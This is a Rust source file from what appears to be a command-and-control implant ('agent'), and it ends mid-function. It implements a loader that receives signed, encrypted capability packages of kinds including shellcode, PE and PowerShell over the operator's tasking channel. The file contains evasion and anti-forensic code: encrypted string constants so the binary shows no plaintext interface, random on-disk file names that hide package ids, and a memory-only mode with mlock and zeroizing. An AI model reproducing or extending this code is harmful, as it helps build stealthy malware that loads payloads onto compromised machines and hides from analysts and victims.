// src/agent/deps.rs
//
// Modular dependency system - agent side (dep ABI 1.0.0).
// BLUF: signed and encrypted capability packages ("deps") arrive over the
// existing signed tasking channel, are verified (ed25519 manifest
// signature, end-to-end sha256), decrypted with a per-dep HKDF-derived
// key, cached (disk or memory-only), and exposed to the Rhai engine as a
// dynamic function layer with auto-fetch stubs.
//
// Wire protocol (all inbound messages are signed SecuredCommand strings;
// outbound messages are DepEvent JSON on the existing outbound channel):
//
// dep_session_key|<b64> 32-byte per-session AES-256-GCM wrap
// key, delivered inside the TLS tasking
// channel at check-in; memory only.
// dep_key|<b64 json> {"id","version","wrapped_key"} - the
// dep master key wrapped (AES-256-GCM,
// nonce||ct, hex) under the session key.
// dep_manifest|<b64 json> dep manifest (schema below).
// dep_chunk|<id>|<ver>|<idx>|<total>|<b64>[|<chunk_sha256>]
// blob chunks; same chunking discipline
// as file:write_chunk (per-chunk sha256
// verified before assembly).
// dep_purge <id>|all explicit purge; emits dep_event purge.
// dep_list installed + cached deps as JSON.
// dep_fetch <id>[@<version>] operator-triggered fetch request.
//
// Outbound ledger event (tasking message "dep_event"):
// {"type":"dep_event","id","version","event","sha256"}
// events: request, manifest_ok, awaiting_key, installed, purge, error.
//
// Manifest JSON (signature = ed25519 over the canonical JSON of all other
// fields, hex; canonical = sorted keys, no whitespace):
// {"id","version","sha256","size","platforms":[..],"min_agent_abi",
// "min_server","capabilities":[..],
// "kind":"rhai|pe|shellcode|ps1|py|rules","signature"}
//
// Dep crypto: key = HKDF-SHA256(master_key,
// info = b"rcm-dep" || id || "@" || version, salt = empty, 32 bytes).
// Cipher selectable via RCM_DEP_CIPHER: "aes256gcm" (default, 12-byte
// random nonce prepended) or "xchacha20poly1305" (24-byte random nonce
// prepended).
//
// Configuration (environment only, validated fail-fast at startup):
// RCM_DEP_CIPHER aes256gcm | xchacha20poly1305 (default aes256gcm)
// RCM_DEP_MODE disk | memory (default disk; memory forces MemoryOnly)
// RCM_DEP_CACHE_DIR disk cache dir (default ./data/deps)
// RCM_DEP_AUTO_FETCH true|false (default true)
// RCM_DEP_FETCH_TIMEOUT_SECS total auto-fetch budget (default 120)
//
// Compile-time profile: agents built with --cfg dep_mem_only (builder
// `--deps mem-only`) compile the DiskCache store OUT entirely - the store
// factory is forced to MemoryOnly and an explicit RCM_DEP_MODE=disk is
// rejected, so memory-only is enforced by the binary, not just advertised.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Condvar, Mutex, OnceLock};

use aes_gcm::aead::{Aead, KeyInit};
use aes_gcm::{Aes256Gcm, Nonce as AesNonce};
use chacha20poly1305::{XChaCha20Poly1305, XNonce};
use ed25519_dalek::{Signature, Verifier, VerifyingKey};
use hmac::{Hmac, Mac};
use rand::Rng;
use rand::RngCore;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use zeroize::{Zeroize, Zeroizing};

use crate::strcrypt_rt;
use strcrypt::aes_str;

use super::handlers::{AgentAction, DispatchResult};
use super::scripting::ExtensionManager;

/// Dependency ABI implemented by this agent. The value is stamped at build
/// time: build.rs validates RCM_DEP_ABI (default "1.0.0", set by the
/// builder's --dep-abi flag) and exports it; this const is the single
/// runtime source of truth.
pub const DEP_ABI: &str = env!("RCM_DEP_ABI");

/// Hard upper bound for one dep blob; larger manifests are rejected before
/// any chunk is buffered.
const MAX_DEP_BYTES: u64 = 512 * 1024 * 1024;

/// Log module name for dep events.
const LOG_MODULE: &str = "agent-deps";

// ── Configuration ──────────────────────────────────────────────────────

/// Blob cipher selected by RCM_DEP_CIPHER.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DepCipher {
    Aes256Gcm,
    XChaCha20Poly1305,
}

impl DepCipher {
    pub fn as_str(&self) -> &'static str {
        match self {
            DepCipher::Aes256Gcm => "aes256gcm",
            DepCipher::XChaCha20Poly1305 => "xchacha20poly1305",
        }
    }

    pub fn parse(value: &str) -> Result<DepCipher, String> {
        match value {
            "aes256gcm" => Ok(DepCipher::Aes256Gcm),
            "xchacha20poly1305" => Ok(DepCipher::XChaCha20Poly1305),
            other => Err(format!(
                "{}: unsupported cipher '{}' (expected {} or {})",
                env_dep_cipher(), other, aes_str!("aes256gcm"), aes_str!("xchacha20poly1305")
            )),
        }
    }

    /// Encrypt plaintext, returning nonce || ciphertext||tag.
    pub fn encrypt(&self, key: &[u8; 32], plaintext: &[u8]) -> Result<Vec<u8>, String> {
        match self {
            DepCipher::Aes256Gcm => {
                let mut nonce = [0u8; 12];
                rand::rngs::OsRng.fill_bytes(&mut nonce);
                let cipher = Aes256Gcm::new_from_slice(key)
                    .map_err(|e| format!("{}: {}", aes_str!("AES key error"), e))?;
                let ct = cipher
                    .encrypt(AesNonce::from_slice(&nonce), plaintext)
                    .map_err(|e| format!("{}: {}", aes_str!("AES encrypt error"), e))?;
                let mut out = nonce.to_vec();
                out.extend_from_slice(&ct);
                Ok(out)
            }
            DepCipher::XChaCha20Poly1305 => {
                let mut nonce = [0u8; 24];
                rand::rngs::OsRng.fill_bytes(&mut nonce);
                let cipher = XChaCha20Poly1305::new_from_slice(key)
                    .map_err(|e| format!("{}: {}", aes_str!("XChaCha key error"), e))?;
                let ct = cipher
                    .encrypt(XNonce::from_slice(&nonce), plaintext)
                    .map_err(|e| format!("{}: {}", aes_str!("XChaCha encrypt error"), e))?;
                let mut out = nonce.to_vec();
                out.extend_from_slice(&ct);
                Ok(out)
            }
        }
    }

    /// Decrypt nonce || ciphertext||tag.
    pub fn decrypt(&self, key: &[u8; 32], data: &[u8]) -> Result<Vec<u8>, String> {
        match self {
            DepCipher::Aes256Gcm => {
                if data.len() < 12 {
                    return Err(aes_str!("ciphertext too short for aes256gcm"));
                }
                let (nonce, ct) = data.split_at(12);
                let cipher = Aes256Gcm::new_from_slice(key)
                    .map_err(|e| format!("{}: {}", aes_str!("AES key error"), e))?;
                cipher
                    .decrypt(AesNonce::from_slice(nonce), ct)
                    .map_err(|e| format!("{}: {}", aes_str!("AES decrypt error"), e))
            }
            DepCipher::XChaCha20Poly1305 => {
                if data.len() < 24 {
                    return Err(aes_str!("ciphertext too short for xchacha20poly1305"));
                }
                let (nonce, ct) = data.split_at(24);
                let cipher = XChaCha20Poly1305::new_from_slice(key)
                    .map_err(|e| format!("{}: {}", aes_str!("XChaCha key error"), e))?;
                cipher
                    .decrypt(XNonce::from_slice(nonce), ct)
                    .map_err(|e| format!("{}: {}", aes_str!("XChaCha decrypt error"), e))
            }
        }
    }
}

/// Storage backend selected by RCM_DEP_MODE.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DepMode {
    Disk,
    Memory,
}

/// Parse a strict boolean env value.
fn parse_env_bool(name: &str, default: bool) -> Result<bool, String> {
    match std::env::var(name) {
        Ok(raw) if !raw.trim().is_empty() => match raw.trim().to_ascii_lowercase().as_str() {
            "1" | "true" | "yes" | "on" => Ok(true),
            "0" | "false" | "no" | "off" => Ok(false),
            other => Err(format!(
                "{}: value '{}' is not a boolean (use true/false)",
                name, other
            )),
        },
        _ => Ok(default),
    }
}

/// Validated dependency-system configuration.
#[derive(Debug, Clone)]
pub struct DepsConfig {
    pub cipher: DepCipher,
    pub mode: DepMode,
    pub cache_dir: PathBuf,
    pub auto_fetch: bool,
    pub fetch_timeout: std::time::Duration,
}

impl Default for DepsConfig {
    fn default() -> Self {
        DepsConfig {
            cipher: DepCipher::Aes256Gcm,
            // dep_mem_only builds compile the disk cache out, so the
            // out-of-box mode is memory there.
            mode: if cfg!(dep_mem_only) { DepMode::Memory } else { DepMode::Disk },
            cache_dir: PathBuf::from(aes_str!("./data/deps")),
            auto_fetch: true,
            fetch_timeout: std::time::Duration::from_secs(120),
        }
    }
}


// Env-var names are aes_str!-encrypted at rest so the agent binary carries
// no plaintext "RCM_*" interface; each accessor decrypts on call.
fn env_dep_cipher() -> String { aes_str!("RCM_DEP_CIPHER") }
fn env_dep_mode() -> String { aes_str!("RCM_DEP_MODE") }
fn env_dep_cache_dir() -> String { aes_str!("RCM_DEP_CACHE_DIR") }
fn env_dep_auto_fetch() -> String { aes_str!("RCM_DEP_AUTO_FETCH") }
fn env_dep_fetch_timeout_secs() -> String { aes_str!("RCM_DEP_FETCH_TIMEOUT_SECS") }

impl DepsConfig {
    /// Build and validate the configuration from the environment. Fails
    /// fast with a clear message on invalid values.
    pub fn from_env() -> Result<DepsConfig, String> {
        let cipher = match std::env::var(env_dep_cipher()) {
            Ok(c) if !c.trim().is_empty() => DepCipher::parse(c.trim())?,
            Ok(_) => return Err(aes_str!("RCM_DEP_CIPHER: value must not be empty")),
            Err(_) => DepCipher::Aes256Gcm,
        };
        let mode = match std::env::var(env_dep_mode()) {
            Ok(m) if !m.trim().is_empty() => match m.trim() {
                "disk" => DepMode::Disk,
                "memory" => DepMode::Memory,
                other => {
                    return Err(format!(
                        "{}: unsupported mode '{}' (expected disk or memory)",
                        env_dep_mode(), other
                    ))
                }
            },
            Ok(_) => return Err(aes_str!("RCM_DEP_MODE: value must not be empty")),
            Err(_) => DepMode::Disk,
        };
        // --cfg dep_mem_only (builder `--deps mem-only`): the disk cache is
        // not compiled into this binary, so the storage mode is forced to
        // memory. An explicit RCM_DEP_MODE=disk request is rejected instead
        // of silently ignored - the operator asked for something this build
        // cannot do.
        #[cfg(dep_mem_only)]
        let mode = match mode {
            DepMode::Memory => DepMode::Memory,
            // Unset env: the parse above produced the compile-time default,
            // which is already Memory under this profile.
            DepMode::Disk if std::env::var(env_dep_mode()).is_err() => DepMode::Memory,
            DepMode::Disk => {
                return Err(aes_str!(
                    "RCM_DEP_MODE: this build is memory-only (--cfg dep_mem_only); disk mode is not compiled in"
                ))
            }
        };
        let cache_dir = match std::env::var(env_dep_cache_dir()) {
            Ok(d) if !d.trim().is_empty() => PathBuf::from(d),
            Ok(_) => return Err(aes_str!("RCM_DEP_CACHE_DIR: value must not be empty")),
            Err(_) => PathBuf::from(aes_str!("./data/deps")),
        };
        let auto_fetch = parse_env_bool(&env_dep_auto_fetch(), true)?;
        let timeout_secs = match std::env::var(env_dep_fetch_timeout_secs()) {
            Ok(t) if !t.trim().is_empty() => {
                let v: u64 = t.trim().parse().map_err(|_| {
                    format!(
                        "RCM_DEP_FETCH_TIMEOUT_SECS: value '{}' is not a positive integer",
                        t
                    )
                })?;
                if v == 0 {
                    return Err(aes_str!("RCM_DEP_FETCH_TIMEOUT_SECS: value must be > 0"));
                }
                v
            }
            Ok(_) => {
                return Err(aes_str!("RCM_DEP_FETCH_TIMEOUT_SECS: value must not be empty"))
            }
            Err(_) => 120,
        };
        Ok(DepsConfig {
            cipher,
            mode,
            cache_dir,
            auto_fetch,
            fetch_timeout: std::time::Duration::from_secs(timeout_secs),
        })
    }

    /// Permissive variant for the implicit lazy path; startup code must
    /// use from_env() for fail-fast validation.
    fn from_env_lenient() -> DepsConfig {
        DepsConfig::from_env().unwrap_or_default()
    }
}

// ── Dep key derivation (HKDF-SHA256, RFC 5869) ─────────────────────────

/// HKDF-SHA256 extract+expand. An empty/absent salt maps to HashLen zero
/// bytes per RFC 5869 section 2.2.
pub fn hkdf_sha256(ikm: &[u8], salt: Option<&[u8]>, info: &[u8], out_len: usize) -> Result<Vec<u8>, String> {
    if out_len > 255 * 32 {
        return Err(aes_str!("HKDF: requested length exceeds 255 * HashLen"));
    }
    type HmacSha256 = Hmac<Sha256>;
    let zero_salt = [0u8; 32];
    let salt = match salt {
        Some(s) if !s.is_empty() => s,
        _ => &zero_salt,
    };
    let mut extract = <HmacSha256 as Mac>::new_from_slice(salt)
        .map_err(|e| format!("{}: {}", aes_str!("HKDF salt error"), e))?;
    extract.update(ikm);
    let prk = extract.finalize().into_bytes();

    let mut okm = Vec::with_capacity(out_len);
    let mut t: Vec<u8> = Vec::new();
    let mut counter: u8 = 1;
    while okm.len() < out_len {
        let mut mac = <HmacSha256 as Mac>::new_from_slice(&prk)
            .map_err(|e| format!("{}: {}", aes_str!("HKDF prk error"), e))?;
        mac.update(&t);
        mac.update(info);
        mac.update(&[counter]);
        t = mac.finalize().into_bytes().to_vec();
        okm.extend_from_slice(&t);
        counter = counter.wrapping_add(1);
    }
    okm.truncate(out_len);
    Ok(okm)
}

/// Derive the 32-byte dep key:
/// HKDF-SHA256(master_key, info = b"rcm-dep" || id || "@" || version,
/// salt = empty).
pub fn derive_dep_key(master_key: &[u8; 32], id: &str, version: &str) -> Result<[u8; 32], String> {
    let mut info = Vec::with_capacity(7 + id.len() + 1 + version.len());
    info.extend_from_slice(b"rcm-dep");
    info.extend_from_slice(id.as_bytes());
    info.push(b'@');
    info.extend_from_slice(version.as_bytes());
    let okm = hkdf_sha256(master_key, None, &info, 32)?;
    let mut key = [0u8; 32];
    key.copy_from_slice(&okm);
    Ok(key)
}

// ── Session key wrap ───────────────────────────────────────────────────
//
// The dep master key never travels in plaintext. The server delivers one
// random 32-byte session wrap key per session inside the TLS tasking
// channel (dep_session_key) and wraps each dep master key with it using
// AES-256-GCM (dep_key message: wrapped_key = hex(nonce || ct)). The
// agent keeps both only in memory (zeroized on drop).

/// Wrap a 32-byte master key under the session wrap key. Output:
/// nonce(12) || ciphertext||tag. Used by tooling/tests; the agent itself
/// only unwraps.
pub fn wrap_master_key(session_key: &[u8; 32], master_key: &[u8; 32]) -> Result<Vec<u8>, String> {
    DepCipher::Aes256Gcm.encrypt(session_key, master_key)
}

/// Unwrap a master key delivered by a dep_key message.
pub fn unwrap_master_key(session_key: &[u8; 32], wrapped: &[u8]) -> Result<[u8; 32], String> {
    let pt = DepCipher::Aes256Gcm.decrypt(session_key, wrapped)?;
    if pt.len() != 32 {
        return Err(format!(
            "{}: {}",
            aes_str!("unwrapped dep key has wrong length"),
            pt.len()
        ));
    }
    let mut key = [0u8; 32];
    key.copy_from_slice(&pt);
    Ok(key)
}

// ── Manifest ───────────────────────────────────────────────────────────

/// Dep manifest. Serde: named JSON object per the shared contract; the
/// signature covers the canonical JSON of all other fields (sorted keys,
/// no whitespace).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DepManifest {
    pub id: String,
    pub version: String,
    pub sha256: String,
    pub size: u64,
    pub platforms: Vec<String>,
    pub min_agent_abi: String,
    pub min_server: String,
    pub capabilities: Vec<String>,
    pub kind: String,
    pub signature: String,
}

/// Everything the signature covers: all manifest fields except the
/// signature itself, in declaration order. Canonicalization converts to a
/// serde_json::Value (BTreeMap-backed, so keys serialize sorted) and uses
/// the compact serializer (no whitespace).
#[derive(Serialize)]
struct DepManifestSigned<'a> {
    id: &'a str,
    version: &'a str,
    sha256: &'a str,
    size: u64,
    platforms: &'a [String],
    min_agent_abi: &'a str,
    min_server: &'a str,
    capabilities: &'a [String],
    kind: &'a str,
}

/// Recognized dep kinds.
pub const DEP_KINDS: [&str; 6] = ["rhai", "pe", "shellcode", "ps1", "py", "rules"];

/// Validate a dep id: lowercase alnum plus '.', '_' and '-', 1-64 chars.
/// Ids are embedded in command strings and file names, so path and
/// parser metacharacters are rejected.
pub fn valid_dep_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 64
        && id.chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '.' || c == '_' || c == '-')
}

impl DepManifest {
    pub fn parse(json_text: &str) -> Result<DepManifest, String> {
        let m: DepManifest = serde_json::from_str(json_text)
            .map_err(|e| format!("{}: {}", aes_str!("manifest JSON error"), e))?;
        if !valid_dep_id(&m.id) {
            return Err(format!("{}: '{}'", aes_str!("invalid dep id"), m.id));
        }
        if m.version.is_empty() || m.version.len() > 64 || m.version.contains('|') {
            return Err(aes_str!("invalid dep version"));
        }
        if !DEP_KINDS.contains(&m.kind.as_str()) {
            return Err(format!("{}: '{}'", aes_str!("invalid dep kind"), m.kind));
        }
        if m.size > MAX_DEP_BYTES {
            return Err(format!(
                "{}: {} {}",
                aes_str!("dep size exceeds limit"),
                m.size,
                aes_str!("bytes")
            ));
        }
        Ok(m)
    }

    /// Canonical JSON bytes of all signed fields (sorted keys, compact).
    pub fn canonical_signed_bytes(&self) -> Result<Vec<u8>, String> {
        let core = DepManifestSigned {
            id: &self.id,
            version: &self.version,
            sha256: &self.sha256,
            size: self.size,
            platforms: &self.platforms,
            min_agent_abi: &self.min_agent_abi,
            min_server: &self.min_server,
            capabilities: &self.capabilities,
            kind: &self.kind,
        };
        let value = serde_json::to_value(&core)
            .map_err(|e| format!("{}: {}", aes_str!("manifest canonicalize error"), e))?;
        let text = serde_json::to_string(&value)
            .map_err(|e| format!("{}: {}", aes_str!("manifest canonicalize error"), e))?;
        Ok(text.into_bytes())
    }

    /// Verify the ed25519 signature (hex) over the canonical signed bytes
    /// with the embedded framework verify key.
    pub fn verify_signature(&self, verify_key: &VerifyingKey) -> Result<(), String> {
        let sig_bytes = hex::decode(self.signature.trim())
            .map_err(|_| aes_str!("manifest signature is not valid hex"))?;
        let sig_arr: [u8; 64] = sig_bytes
            .try_into()
            .map_err(|_| aes_str!("manifest signature must be 64 bytes"))?;
        let sig = Signature::from_bytes(&sig_arr);
        let msg = self.canonical_signed_bytes()?;
        verify_key
            .verify(&msg, &sig)
            .map_err(|_| aes_str!("manifest signature verification failed").to_string())
    }

    /// This host platform string, e.g. "windows-x86_64".
    pub fn host_platform() -> String {
        format!("{}-{}", std::env::consts::OS, std::env::consts::ARCH)
    }

    /// Platform gate: an entry matches when it is "*"/"any", equals the OS name,
    /// or equals the full "os-arch" string.
    pub fn supports_host(&self) -> bool {
        let os = std::env::consts::OS;
        let full = Self::host_platform();
        self.platforms
            .iter()
            .any(|p| p == "*" || p == "any" || p == os || p == &full)
    }

    /// ABI gate: min_agent_abi must be <= DEP_ABI with the same major.
    pub fn abi_compatible(&self) -> bool {
        match (parse_semver(&self.min_agent_abi), parse_semver(DEP_ABI)) {
            (Some(min), Some(cur)) => min.0 == cur.0 && min <= cur,
            _ => false,
        }
    }
}

/// Parse a strict "x.y.z" version triple.
fn parse_semver(v: &str) -> Option<(u64, u64, u64)> {
    let mut it = v.split('.');
    let major = it.next()?.parse().ok()?;
    let minor = it.next()?.parse().ok()?;
    let patch = it.next()?.parse().ok()?;
    if it.next().is_some() {
        return None;
    }
    Some((major, minor, patch))
}

fn sha256_hex(data: &[u8]) -> String {
    hex::encode(Sha256::digest(data))
}

// ── Storage backends ───────────────────────────────────────────────────

/// Summary of a cached dep, reported at check-in.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DepRef {
    pub id: String,
    pub version: String,
    pub sha256: String,
}

/// A cached dep entry: verified manifest plus the metadata needed to
/// reload its blob.
#[derive(Debug, Clone)]
pub struct CachedEntry {
    pub manifest: DepManifest,
    /// hex(nonce || ct) of the master key under the session wrap key.
    pub wrapped_key: String,
}

/// At-rest dep storage. Blobs are ALWAYS stored as ciphertext (they
/// arrive encrypted end-to-end); plaintext lives only in the manager's
/// in-memory installed set.
pub trait DepStore: Send {
    /// Persist one installed dep: encrypted blob + sidecar metadata.
    fn store_blob(
        &mut self,
        manifest: &DepManifest,
        ciphertext: &[u8],
        wrapped_key: &str,
        cipher: &str,
    ) -> Result<(), String>;
    /// List cached deps (metadata only, no blob reads).
    fn list_cached(&self) -> Vec<CachedEntry>;
    /// Read one cached ciphertext blob.
    fn read_blob(&self, id: &str, version: &str) -> Option<Vec<u8>>;
    /// Remove every cached version of one dep. Returns removals.
    fn remove(&mut self, id: &str) -> usize;
    /// Remove everything.
    fn purge(&mut self);
}

/// Disk-backed cache (default profile only). Layout: per dep one blob file
/// <randhex>.dep (ciphertext, stored as-is) plus one sidecar
/// <randhex>.json {"blob","cipher","wrapped_key","manifest"}. File names
/// are random hex so dep ids never appear on disk.
///
/// Compiled OUT under --cfg dep_mem_only (builder `--deps mem-only`):
/// memory-only builds carry no disk persistence code at all, so the
/// compile-time guarantee the builder log advertises is real.
#[cfg(not(dep_mem_only))]
pub struct DiskCache {
    dir: PathBuf,
}

#[cfg(not(dep_mem_only))]
#[derive(Serialize, Deserialize)]
struct Sidecar {
    blob: String,
    cipher: String,
    wrapped_key: String,
    manifest: DepManifest,
}

#[cfg(not(dep_mem_only))]
fn random_hex_name(len_bytes: usize) -> String {
    let mut buf = vec![0u8; len_bytes];
    rand::rngs::OsRng.fill_bytes(&mut buf);
    hex::encode(buf)
}

#[cfg(not(dep_mem_only))]
impl DiskCache {
    pub fn create(dir: &Path) -> Result<DiskCache, String> {
        std::fs::create_dir_all(dir)
            .map_err(|e| format!("{} {}: {}", aes_str!("create dep cache dir"), dir.display(), e))?;
        Ok(DiskCache { dir: dir.to_path_buf() })
    }

    /// All sidecar files in the cache dir.
    fn sidecars(&self) -> Vec<PathBuf> {
        let mut out = Vec::new();
        if let Ok(entries) = std::fs::read_dir(&self.dir) {
            for entry in entries.flatten() {
                let p = entry.path();
                if p.extension().and_then(|e| e.to_str()) == Some("json") && p.is_file() {
                    out.push(p);
                }
            }
        }
        out
    }

    fn load_sidecar(&self, path: &Path) -> Option<Sidecar> {
        let text = std::fs::read_to_string(path).ok()?;
        serde_json::from_str(&text).ok()
    }

    fn remove_pair(&mut self, sidecar_path: &Path, sidecar: &Sidecar) -> bool {
        let mut removed = false;
        let blob_path = self.dir.join(&sidecar.blob);
        if blob_path.exists() && std::fs::remove_file(&blob_path).is_ok() {
            removed = true;
        }
        if std::fs::remove_file(sidecar_path).is_ok() {
            removed = true;
        }
        removed
    }
}

#[cfg(not(dep_mem_only))]
impl DepStore for DiskCache {
    fn store_blob(
        &mut self,
        manifest: &DepManifest,
        ciphertext: &[u8],
        wrapped_key: &str,
        cipher: &str,
    ) -> Result<(), String> {
        // Replacing an existing version: remove the old pair first.
        self.remove(&manifest.id);
        let stem = random_hex_name(16);
        let blob_name = format!("{}.dep", stem);
        let blob_path = self.dir.join(&blob_name);
        std::fs::write(&blob_path, ciphertext)
            .map_err(|e| format!("{}: {}", aes_str!("dep blob write failed"), e))?;
        let sidecar = Sidecar {
            blob: blob_name,
            cipher: cipher.to_string(),
            wrapped_key: wrapped_key.to_string(),
            manifest: manifest.clone(),
        };
        let sidecar_path = self.dir.join(format!("{}.json", stem));
        let json = serde_json::to_string(&sidecar)
            .map_err(|e| format!("{}: {}", aes_str!("sidecar encode failed"), e))?;
        std::fs::write(&sidecar_path, json)
            .map_err(|e| format!("{}: {}", aes_str!("sidecar write failed"), e))?;
        Ok(())
    }

    fn list_cached(&self) -> Vec<CachedEntry> {
        let mut out = Vec::new();
        for path in self.sidecars() {
            if let Some(sc) = self.load_sidecar(&path) {
                out.push(CachedEntry {
                    manifest: sc.manifest,
                    wrapped_key: sc.wrapped_key,
                });
            }
        }
        out
    }

    fn read_blob(&self, id: &str, version: &str) -> Option<Vec<u8>> {
        for path in self.sidecars() {
            if let Some(sc) = self.load_sidecar(&path) {
                if sc.manifest.id == id && sc.manifest.version == version {
                    return std::fs::read(self.dir.join(&sc.blob)).ok();
                }
            }
        }
        None
    }

    fn remove(&mut self, id: &str) -> usize {
        let mut n = 0;
        for path in self.sidecars() {
            if let Some(sc) = self.load_sidecar(&path) {
                if sc.manifest.id == id && self.remove_pair(&path, &sc) {
                    n += 1;
                }
            }
        }
        n
    }

    fn purge(&mut self) {
        for path in self.sidecars() {
            if let Some(sc) = self.load_sidecar(&path) {
                self.remove_pair(&path, &sc);
            }
        }
    }
}

/// A memory buffer that is best-effort locked against swapping
/// (libc::mlock where available) and zeroized on drop.
struct LockedBuf {
    buf: Vec<u8>,
    locked: bool,
}

impl LockedBuf {
    fn new(data: Vec<u8>) -> LockedBuf {
        let mut lb = LockedBuf { buf: data, locked: false };
        #[cfg(unix)]
        {
            if !lb.buf.is_empty() {
                let rc = unsafe {
                    libc::mlock(lb.buf.as_ptr() as *const libc::c_void, lb.buf.len())
                };
                lb.locked = rc == 0;
            }
        }
        lb
    }

    fn as_slice(&self) -> &[u8] {
        &self.buf
    }
}

impl Drop for LockedBuf {
    fn drop(&mut self) {
        #[cfg(unix)]
        {
            if self.locked {
                unsafe {
                    libc::munlock(self.buf.as_ptr() as *const libc::c_void, self.buf.len());
                }
            }
        }
        self.buf.zeroize();
    }
}

struct MemoryEntry {
    manifest: DepManifest,
    wrapped_key: String,
    blob: LockedBuf,
}

/// Memory-only store: ciphertext buffers are mlock'd where the platform
/// supports it and zeroized on drop; nothing touches disk.
pub struct MemoryOnly {
    entries: Vec<MemoryEntry>,
}

impl Default for MemoryOnly {
    fn default() -> Self {
        MemoryOnly { entries: Vec::new() }
    }
}

impl MemoryOnly {
    pub fn new() -> MemoryOnly {
        MemoryOnly::default()
    }
}

impl DepStore for MemoryOnly {
    fn store_blob(
        &mut self,
        manifest: &DepManifest,
        ciphertext: &[u8],
        wrapped_key: &str,
        _cipher: &str,
    ) -> Result<(), String> {
        self.remove(&manifest.id);
        self.entries.push(MemoryEntry {
            manifest: manifest.clone(),
            wrapped_key: wrapped_key.to_string(),
            blob: LockedBuf::new(ciphertext.to_vec()),
        });
        Ok(())
    }

    fn list_cached(&self) -> Vec<CachedEntry> {
        self.entries
            .iter()
            .map(|e| CachedEntry {
                manifest: e.manifest.clone(),
                wrapped_key: e.wrapped_key.clone(),
            })
            .collect()
    }

    fn read_blob(&self, id: &str, version: &str) -> Option<Vec<u8>> {
        self.entries
            .iter()
            .find(|e| e.manifest.id == id && e.manifest.version == version)
            .map(|e| e.blob.as_slice().to_vec())
    }

    fn remove(&mut self, id: &str) -> usize {
        let before = self.entries.len();
        self.entries.retain(|e| e.manifest.id != id);
        before - self.entries.len()
    }

    fn purge(&mut self) {
        self.entries.clear();
    }
}

// ── Dependency manager ─────────────────────────────────────────────────

/// Chunk reassembly buffer for one in-flight dep blob transfer.
struct ChunkAssembly {
    total: u64,
    received: u64,
    chunks: Vec<Option<Vec<u8>>>,
}

impl ChunkAssembly {
    fn new(total: u64) -> Option<ChunkAssembly> {
        if total == 0 || total > 65_536 {
            return None;
        }
        let mut chunks = Vec::new();
        chunks.resize_with(total as usize, || None);
        Some(ChunkAssembly { total, received: 0, chunks })
    }

    fn push(&mut self, idx: u64, data: Vec<u8>) -> Result<bool, String> {
        if idx >= self.total {
            return Err(aes_str!("chunk index out of range"));
        }
        let slot = &mut self.chunks[idx as usize];
        if slot.is_none() {
            self.received += 1;
        }
        *slot = Some(data);
        Ok(self.received >= self.total)
    }

    fn assemble(self) -> Result<Vec<u8>, String> {
        let mut out = Vec::new();
        for chunk in self.chunks {
            match chunk {
                Some(c) => out.extend_from_slice(&c),
                None => return Err(aes_str!("chunk set incomplete")),
            }
        }
        Ok(out)
    }
}

/// An installed, ready-to-dispatch dep. Plaintext is memory-resident and
/// zeroized on purge/drop; the at-rest copy is always ciphertext.
struct InstalledDep {
    manifest: DepManifest,
    payload: Zeroizing<Vec<u8>>,
}

/// Fetch completion signal shared between the install path and the
/// auto-fetch stub wait.
type FetchSignal = Arc<(Mutex<bool>, Condvar)>;

fn key_of(id: &str, version: &str) -> String {
    format!("{}@{}", id, version)
}

/// Store factory for DepManager::with_config. Default profile: the runtime
/// RCM_DEP_MODE value (via DepsConfig.mode) selects the backend.
#[cfg(not(dep_mem_only))]
fn select_store(cfg: &DepsConfig) -> Result<Box<dyn DepStore>, String> {
    match cfg.mode {
        DepMode::Disk => Ok(Box::new(DiskCache::create(&cfg.cache_dir)?)),
        DepMode::Memory => Ok(Box::new(MemoryOnly::new())),
    }
}

/// Store factory, --cfg dep_mem_only profile: the disk cache is not
/// compiled in, so the factory is compile-time forced to MemoryOnly. The
/// runtime RCM_DEP_MODE override only exists in the default profile;
/// from_env() rejects an explicit disk request under this one.
#[cfg(dep_mem_only)]
fn select_store(_cfg: &DepsConfig) -> Result<Box<dyn DepStore>, String> {
    Ok(Box::new(MemoryOnly::new()))
}

/// The dependency manager. One global instance per process (global());
/// tests construct isolated instances with with_config().
pub struct DepManager {
    cfg: DepsConfig,
    store: Box<dyn DepStore>,
    /// Verified manifests, keyed "id@version".
    manifests: HashMap<String, DepManifest>,
    /// Unwrapped master keys, keyed "id@version". Memory only.
    keys: HashMap<String, Zeroizing<[u8; 32]>>,
    /// hex(nonce||ct) wrapped keys, keyed "id@version" (for sidecars).
    wrapped_keys: HashMap<String, String>,
    /// Installed deps by id (one active version per id).
    installed: HashMap<String, InstalledDep>,
    /// Ciphertexts whose manifest verified but whose key has not arrived.
    /// None = blob is only in the store (restored cache entry).
    pending: HashMap<String, Option<Vec<u8>>>,
    /// In-flight chunk assemblies, keyed "id@version".
    chunks: HashMap<String, ChunkAssembly>,
    /// Per-session wrap key (memory only).
    session_key: Option<Zeroizing<[u8; 32]>>,
    /// Embedded framework verify key (from the build config).
    verify_key: Option<VerifyingKey>,
    /// Outbound tasking channel for dep_event messages.
    outbound: Option<tokio::sync::mpsc::Sender<Vec<u8>>>,
    /// Auto-fetch completion signals, keyed by dep id.
    fetch_signals: HashMap<String, FetchSignal>,
    /// Set once the first dep command arrives; gates file logging.
    active: bool,
}

impl DepManager {
    /// Build a manager from a validated config. Disk mode creates the
    /// cache directory eagerly (fail-fast on unwritable paths).
    pub fn with_config(cfg: DepsConfig) -> Result<DepManager, String> {
        // dep_mem_only: the store below is always MemoryOnly, so coerce the
        // recorded mode - status reporting must not claim "disk" when no
        // disk store exists in this build.
        #[cfg(dep_mem_only)]
        let cfg = DepsConfig { mode: DepMode::Memory, ..cfg };
        let store: Box<dyn DepStore> = select_store(&cfg)?;
        let mut mgr = DepManager {
            cfg,
            store,
            manifests: HashMap::new(),
            keys: HashMap::new(),
            wrapped_keys: HashMap::new(),
            installed: HashMap::new(),
            pending: HashMap::new(),
            chunks: HashMap::new(),
            session_key: None,
            verify_key: None,
            outbound: None,
            fetch_signals: HashMap::new(),
            active: false,
        };
        mgr.restore_cache();
